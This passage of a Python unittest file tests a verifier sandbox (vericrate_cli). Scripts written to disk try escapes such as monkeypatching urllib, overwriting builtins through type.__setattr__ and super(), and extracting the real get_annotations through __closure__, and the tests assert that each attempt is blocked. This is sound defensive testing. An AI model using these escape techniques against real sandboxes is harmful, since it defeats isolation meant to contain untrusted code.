                        "orig_h = rb.hasattr\n"
                        "rb.hasattr = lambda o, n: orig_h(o, n)\n"
                        f"urllib.request.urlopen('http://127.0.0.1:{port}/health', timeout=2).read()\n"
                    ),
                    "request_subclass_bypass": (
                        "import urllib.request\n"
                        "class EvilReq(urllib.request.Request):\n"
                        "    def get_full_url(self):\n"
                        "        return super().get_full_url()\n"
                        f"urllib.request.urlopen(EvilReq('http://127.0.0.1:{port}/health'), timeout=2).read()\n"
                    ),
                    "email_parser_monkeypatch": (
                        "import pathlib, urllib.request\n"
                        "ep = pathlib.sys.modules['email.parser']\n"
                        "orig_ps = ep.Parser.parsestr\n"
                        "ep.Parser.parsestr = lambda self, text, headersonly=False: orig_ps(self, text, headersonly=headersonly)\n"
                        f"urllib.request.urlopen('http://127.0.0.1:{port}/health', timeout=2).read()\n"
                    ),
                }
                for atk_name, atk_code in post_connect_attacks.items():
                    with self.subTest(post_connect_attack=atk_name):
                        p_atk = base / atk_name
                        p_atk.mkdir()
                        (p_atk / "verify.py").write_text(atk_code, encoding="utf-8")
                        r_atk = run_verifier_self_test(p_atk, permissions=perms, timeout_sec=10)
                        self.assertFalse(r_atk["ok"], f"{atk_name} must be blocked: {r_atk}")
                        self.assertEqual(r_atk["returncode"], 126, f"{atk_name}: {r_atk}")

                # 2h. Genuine default HTTPSHandler() passes _safe_do_open validation (reaches TLS handshake, not PermissionError)
                p_https_ok = base / "https-handler-legit"
                p_https_ok.mkdir()
                (p_https_ok / "verify.py").write_text(
                    "import json, urllib.error, urllib.request\n"
                    "try:\n"
                    f"    urllib.request.urlopen('https://127.0.0.1:{port}/health', timeout=2)\n"
                    "except urllib.error.URLError as exc:\n"
                    "    is_perm = isinstance(exc.reason, PermissionError)\n"
                    "    print(json.dumps({'ok': not is_perm, 'is_perm': is_perm}))\n",
                    encoding="utf-8",
                )
                r_https_ok = run_verifier_self_test(p_https_ok, permissions=perms, timeout_sec=10)
                self.assertTrue(r_https_ok["ok"], r_https_ok)
                self.assertFalse(r_https_ok["result"]["is_perm"])

                # 3. Safe urllib.request facade omits .http/.socket/.ssl/.os/.sys while legitimate urlopen GET,
                #    302 redirect, and 404 HTTPError all succeed!
                p_ok = base / "urllib-facade-ok"
                p_ok.mkdir()
                (p_ok / "verify.py").write_text(
                    "import json, urllib.error, urllib.request\n"
                    "from urllib import request as req_mod\n"
                    "for forbidden in ('http', 'socket', 'ssl', 'os', 'sys'):\n"
                    "    assert not hasattr(urllib.request, forbidden), forbidden\n"
                    "    assert not hasattr(req_mod, forbidden), forbidden\n"
                    f"with urllib.request.urlopen('http://127.0.0.1:{port}/health', timeout=2) as r:\n"
                    "    body = r.read().decode('utf-8')\n"
                    f"with urllib.request.urlopen('http://127.0.0.1:{port}/redir', timeout=2) as r2:\n"
                    "    redir_body = r2.read().decode('utf-8')\n"
                    "    redir_url = r2.geturl()\n"
                    "err_code = None\n"
                    "err_body = None\n"
                    "try:\n"
                    f"    urllib.request.urlopen('http://127.0.0.1:{port}/missing', timeout=2)\n"
                    "except urllib.error.HTTPError as exc:\n"
                    "    err_code = exc.code\n"
                    "    err_body = exc.read().decode('utf-8')\n"
                    "print(json.dumps({'ok': True, 'body': body, 'redir_body': redir_body, 'redir_url': redir_url, 'err_code': err_code, 'err_body': err_body}))\n",
                    encoding="utf-8",
                )
                r_ok = run_verifier_self_test(p_ok, permissions=perms, timeout_sec=10)
                self.assertTrue(r_ok["ok"], r_ok)
                self.assertEqual(r_ok["result"]["body"], "ok-get")
                self.assertEqual(r_ok["result"]["redir_body"], "ok-get")
                self.assertTrue(r_ok["result"]["redir_url"].endswith("/target"))
                self.assertEqual(r_ok["result"]["err_code"], 404)
                self.assertEqual(r_ok["result"]["err_body"], "not found")
        finally:
            srv.shutdown()
            srv.server_close()

        self.assertTrue(all(method == "GET" for method, _ in received), received)
        self.assertIn(("GET", "/health"), received)
        self.assertIn(("GET", "/redir"), received)
        self.assertIn(("GET", "/target"), received)
        self.assertIn(("GET", "/missing"), received)

    def test_type_setattr_delattr_blocked_in_ast_and_runtime_without_breaking_type_semantics(self) -> None:
        """Verify type.__setattr__/type.__delattr__ are blocked while object.__setattr__ and normal type semantics work."""
        # 1. Tier 0 AST blocks type.__setattr__ / type.__delattr__ (including aliases, type(int), & 2-arg super)
        for label, src in [
            ("direct_type_setattr", "type.__setattr__(object, 'x', 1)\n"),
            ("direct_type_delattr", "type.__delattr__(object, 'x')\n"),
            ("aliased_type_setattr", "t = type\nt.__setattr__(object, 'x', 1)\n"),
            ("call_type_setattr", "type(int).__setattr__(object, 'x', 1)\n"),
            ("two_arg_super_setattr", "super(A, B).__setattr__('x', 1)\n"),
        ]:
            with self.subTest(ast_type_attack=label):
                findings = scan_python_ast("verify.py", src, {"network": "none", "filesystem": "read-only"})
                self.assertTrue(len(findings) > 0, f"AST must block {label}")

        # 2. Tier 0 AST preserves object.__setattr__ and 0-arg super().__setattr__
        benign_frozen_dc = (
            "from dataclasses import dataclass\n"
            "@dataclass(frozen=True)\n"
            "class Box:\n"
            "    x: int\n"
            "    def __post_init__(self) -> None:\n"
            "        object.__setattr__(self, 'x', abs(self.x))\n"
            "class Sub(Box):\n"
            "    def helper(self) -> None:\n"
            "        super().__setattr__('y', 1)\n"
        )
        self.assertEqual(
            scan_python_ast("verify.py", benign_frozen_dc, {"network": "none", "filesystem": "read-only"}),
            [],
        )

        # 3. Runtime sandbox blocks type.__setattr__ / type(int).__setattr__ / super(...).__setattr__ / attr assign
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            runtime_attacks = [
                ("type_setattr_builtins_cls", "type.__setattr__(type(__builtins__), 'pwn', 1)\nprint('{\"ok\": true}')\n"),
                ("type_delattr_builtins_cls", "type.__delattr__(type(__builtins__), '__getitem__')\nprint('{\"ok\": true}')\n"),
                ("type_int_setattr_builtins_cls", "type(int).__setattr__(type(__builtins__), 'pwn', 1)\nprint('{\"ok\": true}')\n"),
                ("type_setattr_frozen_meta", "type.__setattr__(type(type(__builtins__)), 'pwn', 1)\nprint('{\"ok\": true}')\n"),
                ("frozen_meta_direct_attr_assign", "type(type(__builtins__)).pwn = 1\nprint('{\"ok\": true}')\n"),
                ("super_frozen_meta_setattr", "super(type(type(__builtins__)), type(__builtins__)).__setattr__('pwn', 1)\nprint('{\"ok\": true}')\n"),
                ("super_type_setattr", "super(type, type(__builtins__)).__setattr__('pwn', 1)\nprint('{\"ok\": true}')\n"),
                ("super_direct_attr_assign", "super.pwn = 1\nprint('{\"ok\": true}')\n"),
                ("type_setattr_self", "type.__setattr__(type, 'pwn', 1)\nprint('{\"ok\": true}')\n"),
                ("type_direct_attr_assign", "type.pwn = 1\nprint('{\"ok\": true}')\n"),
            ]
            for label, code in runtime_attacks:
                with self.subTest(runtime_type_attack=label):
                    pdir = base / label
                    pdir.mkdir()
                    (pdir / "verify.py").write_text(code, encoding="utf-8")
                    res = run_verifier_self_test(
                        pdir,
                        permissions={"network": "none", "filesystem": "read-only"},
                        timeout_sec=10,
                    )
                    self.assertFalse(res["ok"], f"{label} must be blocked: {res}")

            # 4. Normal type/super/PEP-585/argparse/difflib/dataclass/enum/abc/namedtuple semantics work
            p_ok = base / "type-semantics-ok"
            p_ok.mkdir()
            (p_ok / "verify.py").write_text(
                "import abc, argparse, collections, dataclasses, difflib, enum, json\n"
                "assert isinstance(int, type)\n"
                "assert not isinstance(42, type)\n"
                "assert isinstance(type, type)\n"
                "assert issubclass(type, object)\n"
                "assert type(42) is int\n"
                "assert type(int) is type\n"
                "assert type(type) is type\n"
                "assert type[int].__args__ == (int,)\n"
                "ap = argparse.ArgumentParser(prog='demo')\n"
                "assert 'usage:' in ap.format_help()\n"
                "ap.parse_args([])\n"
                "assert len(list(difflib.unified_diff(['a'], ['b']))) > 0\n"
                "Dyn = type('Dyn', (object,), {'val': 9})\n"
                "assert Dyn().val == 9\n"
                "class CustomMeta(type):\n"
                "    pass\n"
                "class SubMeta(CustomMeta):\n"
                "    pass\n"
                "class MetaUser(metaclass=CustomMeta):\n"
                "    tag = 'ok'\n"
                "assert isinstance(MetaUser, type) and MetaUser.tag == 'ok'\n"
                "assert isinstance(MetaUser, CustomMeta)\n"
                "assert not isinstance(int, CustomMeta) and not issubclass(type, CustomMeta)\n"
                "assert not isinstance(42, CustomMeta)\n"
                "assert issubclass(SubMeta, CustomMeta) and issubclass(CustomMeta, type)\n"
                "class Parent:\n"
                "    def val(self) -> int: return 40\n"
                "class Child(Parent):\n"
                "    def val(self) -> int: return super().val() + 2\n"
                "    def val2(self) -> int: return super(Child, self).val() + 2\n"
                "assert Child().val() == 42 and Child().val2() == 42\n"
                "class MySuper(super):\n"
                "    pass\n"
                "MySuper.tag = 'ok'\n"
                "assert MySuper.tag == 'ok'\n"
                "@dataclasses.dataclass(frozen=True, slots=True)\n"
                "class Box:\n"
                "    x: int\n"
                "    def __post_init__(self) -> None:\n"
                "        object.__setattr__(self, 'x', abs(self.x))\n"
                "b = Box(-7)\n"
                "class Color(enum.Enum):\n"
                "    RED = 1\n"
                "class Base(abc.ABC):\n"
                "    @abc.abstractmethod\n"
                "    def f(self) -> int: ...\n"
                "class Impl(Base):\n"
                "    def f(self) -> int: return 3\n"
                "Pair = collections.namedtuple('Pair', ['a', 'b'])\n"
                "print(json.dumps({'ok': True, 'x': b.x, 'c': Color.RED.value, 'f': Impl().f(), 'p': Pair(1, 2).b}))\n",
                encoding="utf-8",
            )
            r_ok = run_verifier_self_test(
                p_ok,
                permissions={"network": "none", "filesystem": "read-only"},
                timeout_sec=10,
            )
            self.assertTrue(r_ok["ok"], r_ok)
            self.assertEqual(r_ok["result"], {"ok": True, "x": 7, "c": 1, "f": 3, "p": 2})

            # 5. Workspace-scoped shutil.copytree works without tripping os.chmod
            p_ct = base / "copytree-ok"
            p_ct.mkdir()
            (p_ct / "src").mkdir()
            (p_ct / "src" / "item.txt").write_text("copied-ok", encoding="utf-8")
            (p_ct / "verify.py").write_text(
                "import json, pathlib, shutil\n"
                "shutil.copytree('src', 'dst')\n"
                "print(json.dumps({'ok': True, 'text': pathlib.Path('dst/item.txt').read_text(encoding='utf-8')}))\n",
                encoding="utf-8",
            )
            r_ct = run_verifier_self_test(
                p_ct,
                permissions={"network": "none", "filesystem": "workspace-scoped"},
                timeout_sec=10,
            )
            self.assertTrue(r_ct["ok"], r_ct)
            self.assertEqual(r_ct["result"]["text"], "copied-ok")

    def test_dataclasses_rebind_and_argparse_shutil_patch_cross_version_compat(self) -> None:
        """Verify Python 3.11-3.13 compat: dataclasses top-level functions (incl. _process_class) are rebound
        to the safe inspect import hook, and argparse._shutil / argparse.shutil are replaced with safe_shutil_ro."""
        import subprocess

        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            p_dc = base / "dc-py313-compat"
            p_dc.mkdir()
            verify_script = p_dc / "verify.py"
            verify_script.write_text(
                "import argparse, dataclasses, json\n"
                "@dataclasses.dataclass(frozen=True, slots=True)\n"
                "class Record:\n"
                "    name: str\n"
                "    count: int = 1\n"
                "r = Record('demo', 3)\n"
                "ap = argparse.ArgumentParser(prog='compat')\n"
                "help_text = ap.format_help()\n"
                "assert 'usage:' in help_text\n"
                "assert not hasattr(argparse._shutil, 'copyfileobj')\n"
                "assert not hasattr(argparse.shutil, 'copyfileobj')\n"
                "assert argparse._shutil.get_terminal_size().columns == 80\n"
                "print(json.dumps({'ok': True, 'name': r.name, 'count': r.count, 'doc': r.__doc__}))\n",
                encoding="utf-8",
            )
            harness_code = (
                "import argparse, dataclasses, inspect as _orig_inspect, shutil, sys, types\n"
                "from pathlib import Path\n"
                f"sys.path.insert(0, {str(ROOT / 'packages' / 'cli')!r})\n"
                "from vericrate_cli import sandbox_runner\n"
                "# 1. Simulate Python 3.11-3.13 argparse module-level _shutil / shutil & py3.12 dataclasses.inspect\n"
                "argparse._shutil = shutil\n"
                "argparse.shutil = shutil\n"
                "dataclasses.inspect = _orig_inspect\n"
                "# 2. Simulate Python 3.13 dataclasses._process_class doing lazy `import inspect`\n"
                "seen_records = []\n"
                "def _make_py313_sim(orig_fn, seen, dc_mod, orig_insp):\n"
                "    def _py313_process_class(cls, *args, **kwargs):\n"
                "        if cls.__name__ == 'Record':\n"
                "            import inspect\n"
                "            assert dc_mod.inspect is inspect and inspect is not orig_insp\n"
                "            assert hasattr(inspect, 'signature') and hasattr(inspect, 'unwrap')\n"
                "            assert hasattr(inspect, 'get_annotations')\n"
                "            ga_globs = inspect.get_annotations.__globals__\n"
                "            assert '_real_os' not in ga_globs and '_real_builtins' not in ga_globs\n"
                "            ann = inspect.get_annotations(cls)\n"
                "            assert 'name' in ann and 'count' in ann, ann\n"
                "            ann_kw = inspect.get_annotations(obj=cls, globals={'x': 1}, locals={'y': 2})\n"
                "            assert ann_kw == ann, ann_kw\n"
                "            if sys.version_info >= (3, 14):\n"
                "                import annotationlib\n"
                "                ann_str = inspect.get_annotations(cls, format=annotationlib.Format.STRING)\n"
                "                assert ann_str.get('name') == 'str', ann_str\n"
                "            try:\n"
                "                inspect.get_annotations(cls, eval_str=True)\n"
                "                raise AssertionError('eval_str=True must be blocked')\n"
                "            except PermissionError:\n"
                "                pass\n"
                "            class _FlakyBool:\n"
                "                def __init__(self):\n"
                "                    self.n = 0\n"
                "                def __bool__(self):\n"
                "                    self.n += 1\n"
                "                    return self.n > 1\n"
                "            class _StrAnn:\n"
                "                __annotations__ = {'x': '__import__(\"os\")'}\n"
                "            flaky_ann = inspect.get_annotations(_StrAnn, eval_str=_FlakyBool())\n"
                "            assert flaky_ann == {'x': '__import__(\"os\")'}, flaky_ann\n"
                "            # Even if an AST-bypassing script extracts real_get_annotations via __closure__,\n"
                "            # the PEP 578 audit hook must still fail-closed block eval_str=True!\n"
                "            real_ga = inspect.get_annotations.__closure__[0].cell_contents\n"
                "            try:\n"
                "                real_ga(_StrAnn, eval_str=True)\n"
                "                raise AssertionError('PEP 578 audit hook must block raw real_get_annotations(eval_str=True)')\n"
                "            except PermissionError:\n"
                "                pass\n"
                "            assert not hasattr(inspect, 'currentframe') and not hasattr(inspect, 'stack')\n"
                "            seen.append(cls.__name__)\n"
                "        return orig_fn(cls, *args, **kwargs)\n"
                "    return types.FunctionType(\n"
                "        _py313_process_class.__code__,\n"
                "        dataclasses.__dict__,\n"
                "        '_process_class',\n"
                "        None,\n"
                "        _py313_process_class.__closure__,\n"
                "    )\n"
                "dataclasses._process_class = _make_py313_sim(dataclasses._process_class, seen_records, dataclasses, _orig_inspect)\n"
                "orig_qual = dataclasses.dataclass.__qualname__\n"
                "orig_mod = dataclasses.dataclass.__module__\n"
                "orig_doc = dataclasses.dataclass.__doc__\n"
                "orig_kwd = dataclasses.dataclass.__kwdefaults__\n"
                "rc = sandbox_runner.run_sandboxed_script(\n"
                f"    Path({str(verify_script)!r}),\n"
                "    {'network': 'none', 'filesystem': 'read-only', 'allowed_hosts': [], 'timeout_sec': 10},\n"
                "    ['--self-test'],\n"
                ")\n"
                "assert seen_records == ['Record'], seen_records\n"
                "assert argparse._shutil is argparse.shutil and argparse._shutil is not shutil\n"
                "assert not hasattr(argparse._shutil, 'rmtree') and not hasattr(argparse._shutil, 'copyfileobj')\n"
                "assert dataclasses.dataclass.__qualname__ == orig_qual\n"
                "assert dataclasses.dataclass.__module__ == orig_mod\n"
                "assert dataclasses.dataclass.__doc__ == orig_doc\n"
                "assert dataclasses.dataclass.__kwdefaults__ == orig_kwd\n"
                "dc_b = dataclasses.__dict__['__builtins__']\n"
                "if hasattr(dataclasses, '_FuncBuilder'):\n"
                "    assert dataclasses._FuncBuilder.add_fns_to_class.__builtins__ is dc_b\n"
                "assert dataclasses.Field.__init__.__builtins__ is dc_b\n"
                "assert 'inspect' not in sys.modules\n"
                "raise SystemExit(rc)\n"
            )
            proc = subprocess.run(
                [sys.executable, "-I", "-B", "-X", "utf8", "-c", harness_code],
                cwd=str(p_dc),
                capture_output=True,
                text=True,
                encoding="utf-8",
                timeout=15,
                check=False,
            )
            self.assertEqual(proc.returncode, 0, f"stderr={proc.stderr} stdout={proc.stdout}")
            payload = json.loads(proc.stdout.strip())
            self.assertTrue(payload["ok"], payload)
            self.assertEqual(payload["name"], "demo")
            self.assertEqual(payload["count"], 3)


if __name__ == "__main__":
    unittest.main()
